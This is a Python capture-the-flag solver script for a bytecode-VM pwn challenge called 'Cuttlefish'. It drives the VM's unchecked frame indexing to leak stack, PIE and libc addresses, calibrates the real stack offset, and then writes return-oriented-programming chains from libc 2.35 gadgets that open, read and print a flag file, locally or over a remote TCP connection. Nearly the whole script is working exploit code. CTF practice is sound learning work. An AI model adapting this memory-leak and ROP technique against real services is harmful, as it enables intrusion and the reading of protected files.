#!/usr/bin/env python3
"""Cuttlefish solver (bytecode VM pwn).

usage:
  CF_BASE=<handout dir> cuttlefish_solve.py local
  cuttlefish_solve.py remote HOST PORT
  FLAG_PATH overrides /flag.txt (local tests only)

Stages (each one is one VM run / one TCP connection):
  1. calibrate  - dump memory around the frame, find the saved PIE return
                  address to pin down the real stack offset D.
  2. fd probe   - open(path), learn the descriptor the server returns.
  3. flag       - open(path), read(fd), write(1, buf); prints the flag.
"""
import os, re, socket, struct, subprocess, sys

M64 = (1 << 64) - 1
p64 = lambda x: struct.pack("<Q", x & M64)
u64 = lambda b: struct.unpack("<Q", b)[0]

# ---- VM encoding (opcodes from disassembly of fcn.00001250) ----
IN_R   = lambda r: bytes([0x41, r])          # reg[r] = next 8 stdin bytes
OUT_R  = lambda r: bytes([0x40, r])          # stdout <- reg[r]
AREAD  = lambda d, s: bytes([0x30, d, s])    # reg[d] = frame[reg[s]]
AWRITE = lambda d, s: bytes([0x31, d, s])    # frame[reg[d]] = reg[s]

# frame slot k is at rsp + 0x40 + 8*k; the index is an unbounded register value
SLOT_R12, SLOT_RET, SLOT_LIBC = 37, 39, 45
D_CALIB = 0x2b0                 # first guess (local gdb measurement)
OFF_LIBC_RET = 0x29d90          # return into __libc_start_call_main
OFF_PIE_RET = 0x1761            # return into main

# libc 2.35 (sha256 fd9f1812...) offsets
POP_RDI, POP_RSI = 0x2a3e5, 0x2be51
POP_RDX_R12, POP_RDX_RBX = 0x11f277, 0x90399
STORE_RAX = 0x3a410             # mov [rdx], rax ; ret
OPEN, READ, WRITE, EXIT = 0x114470, 0x114760, 0x114800, 0x45580

PATH = os.environ.get("FLAG_PATH", "/flag.txt").encode() + b"\x00"
K_PATH, K_FD, K_BUF = 2, 12, 16      # frame slots: path, fd store, read buffer
K_RET = SLOT_RET                    # ROP chain starts at the saved return slot
BUF_LEN = 0x80


def slot_addr(rsp, k):
    return rsp + 0x40 + 8 * k


def chain_window(rsp, libc, start_k, nq):
    return [libc + POP_RDI, 1, libc + POP_RSI, slot_addr(rsp, start_k),
            libc + POP_RDX_R12, 8 * nq, 0, libc + WRITE,
            libc + POP_RDI, 0, libc + EXIT]


def chain_open_fd(rsp, libc):
    return [libc + POP_RDI, slot_addr(rsp, K_PATH), libc + POP_RSI, 0,
            libc + POP_RDX_R12, 0, 0, libc + OPEN,
            libc + POP_RDX_RBX, slot_addr(rsp, K_FD), 0, libc + STORE_RAX,
            libc + POP_RDI, 1, libc + POP_RSI, slot_addr(rsp, K_FD),
            libc + POP_RDX_R12, 8, 0, libc + WRITE,
            libc + POP_RDI, 0, libc + EXIT]


def chain_flag(rsp, libc, fd):
    return [libc + POP_RDI, slot_addr(rsp, K_PATH), libc + POP_RSI, 0,
            libc + POP_RDX_R12, 0, 0, libc + OPEN,
            libc + POP_RDI, fd, libc + POP_RSI, slot_addr(rsp, K_BUF),
            libc + POP_RDX_R12, BUF_LEN, 0, libc + READ,
            libc + POP_RDI, 1, libc + POP_RSI, slot_addr(rsp, K_BUF),
            libc + POP_RDX_R12, BUF_LEN, 0, libc + WRITE,
            libc + POP_RDI, 0, libc + EXIT]


def write_pairs(rsp, chain):
    """(absolute address, value): path string, then ROP chain at the return slot."""
    pairs = []
    path = PATH + b"\x00" * ((-len(PATH)) % 8)
    for i in range(0, len(path), 8):
        pairs.append((slot_addr(rsp, K_PATH + i // 8), u64(path[i:i + 8])))
    for j, v in enumerate(chain):
        pairs.append((slot_addr(rsp, K_RET + j), v))
    return pairs


def n_writes_for(chain_len):
    return len(PATH + b"\x00" * ((-len(PATH)) % 8)) // 8 + chain_len


def build_program(n_leaks, n_writes):
    prog = b""
    for _ in range(n_leaks):
        prog += IN_R(1) + AREAD(0, 1) + OUT_R(0)
    for _ in range(n_writes):
        prog += IN_R(1) + IN_R(2) + AWRITE(1, 2)
    return prog


class Target:
    def __init__(self, mode, host=None, port=None):
        self.mode = mode
        if mode == "remote":
            self.sock = socket.create_connection((host, port), timeout=20)
            self.proc = None
        else:
            base = os.environ.get("CF_BASE", ".")      # dir with cuttlefish + loader + libc
            self.sock = None
            self.proc = subprocess.Popen(
                [base + "/ld-linux-x86-64.so.2", "--library-path", base, base + "/cuttlefish"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                cwd=os.environ.get("LOCAL_CWD", base))

    def send(self, data):
        if self.sock:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            c = self.sock.recv(n - len(buf)) if self.sock else self.proc.stdout.read(n - len(buf))
            if not c:
                raise EOFError("closed after %d/%d bytes" % (len(buf), n))
            buf += c
        return buf

    def recv_line(self):
        out = b""
        while not out.endswith(b"\n"):
            c = self.sock.recv(1) if self.sock else self.proc.stdout.read(1)
            if not c:
                break
            out += c
        return out

    def recv_until_eof(self):
        out = b""
        try:
            while True:
                c = self.sock.recv(4096) if self.sock else self.proc.stdout.read1(4096)
                if not c:
                    break
                out += c
        except socket.timeout:
            pass
        return out

    def close(self):
        if self.sock:
            self.sock.close()
        if self.proc:
            self.proc.kill()


def run(mode, host, port, make_chain, D):
    """One VM run: leak (S, PIE ret, libc ret), then write the chain.

    make_chain(rsp, libc) -> list of qwords (chain must stay the same length
    for the program to be built before the leaks are known)."""
    t = Target(mode, host, port)
    try:
        chain_len = len(make_chain(0x7000_0000_0000, 0x7000_0000_0000))
        prog = build_program(3, n_writes_for(chain_len))
        t.send(struct.pack("<I", len(prog)) + prog)
        t.recv_line()                                  # "ink loaded. running."

        def leak(k):
            t.send(p64(k))
            return u64(t.recv_exact(8))

        s = leak(SLOT_R12)
        pie_ret = leak(SLOT_RET)
        libc_ret = leak(SLOT_LIBC)
        rsp = (s - D) & M64
        libc = (libc_ret - OFF_LIBC_RET) & M64
        assert libc & 0xfff == 0, "libc base not page aligned"
        assert pie_ret & 0xfff == OFF_PIE_RET & 0xfff, "unexpected return slot"
        pairs = write_pairs(rsp, make_chain(rsp, libc))
        assert len(pairs) == n_writes_for(chain_len)
        base = slot_addr(rsp, 0)
        for addr, val in pairs:
            idx = ((addr - base) >> 3) & M64           # exact: addresses are 8-aligned
            t.send(p64(idx) + p64(val))
        if mode == "remote":
            t.sock.shutdown(socket.SHUT_WR)
        return {"S": s, "pie_ret": pie_ret, "libc": libc, "rsp": rsp,
                "out": t.recv_until_eof()}
    finally:
        t.close()


def calibrate(mode, host, port):
    """Find the real D (= leaked saved-r12 value minus the real rsp).

    The chain dumps 40 qwords from slot 20 of the believed frame. The saved
    r12 (slot 37, never written) equals the leaked value S, so its position
    in the dump gives delta = real_rsp - believed_rsp, and D = D_CALIB - delta.
    (The return slot itself is overwritten by the chain, so it cannot be used.)"""
    start_k, nq = 20, 40
    r = run(mode, host, port, lambda rsp, libc: chain_window(rsp, libc, start_k, nq), D_CALIB)
    out, s = r["out"], r["S"]
    if len(out) < 8 * nq:
        raise RuntimeError("window dump short: %d bytes" % len(out))
    expect = SLOT_R12 - start_k
    hits = [i for i in range(nq) if u64(out[8 * i:8 * i + 8]) == s and abs(i - expect) <= 2]
    if len(hits) != 1:
        raise RuntimeError("saved-r12 value not found near expected slot: %r" % hits)
    w = hits[0]
    delta = 8 * (w - (SLOT_R12 - start_k))          # real_rsp - believed_rsp
    D = D_CALIB - delta
    sys.stderr.write("[calibrate] window index %d, delta=%d, D=%#x\n" % (w, delta, D))
    return D


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "local"
    host = sys.argv[2] if mode == "remote" else None
    port = int(sys.argv[3]) if mode == "remote" else None

    D = calibrate(mode, host, port)

    r = run(mode, host, port, lambda rsp, libc: chain_open_fd(rsp, libc), D)
    fd = u64(r["out"][:8]) if len(r["out"]) >= 8 else None
    sys.stderr.write("[+] fd from open(): %s\n" % fd)
    if fd is None or fd > 64:
        sys.stderr.write("[-] open() failed, raw=%r\n" % r["out"][:16])
        return

    r = run(mode, host, port, lambda rsp, libc: chain_flag(rsp, libc, fd), D)
    m = re.search(rb"BYPASS_CTF\{[^}\r\n]*\}", r["out"])
    if m:
        print(m.group(0).decode())
    else:
        sys.stderr.write("[-] flag not found, raw=%r\n" % r["out"][:200])


if __name__ == "__main__":
    main()
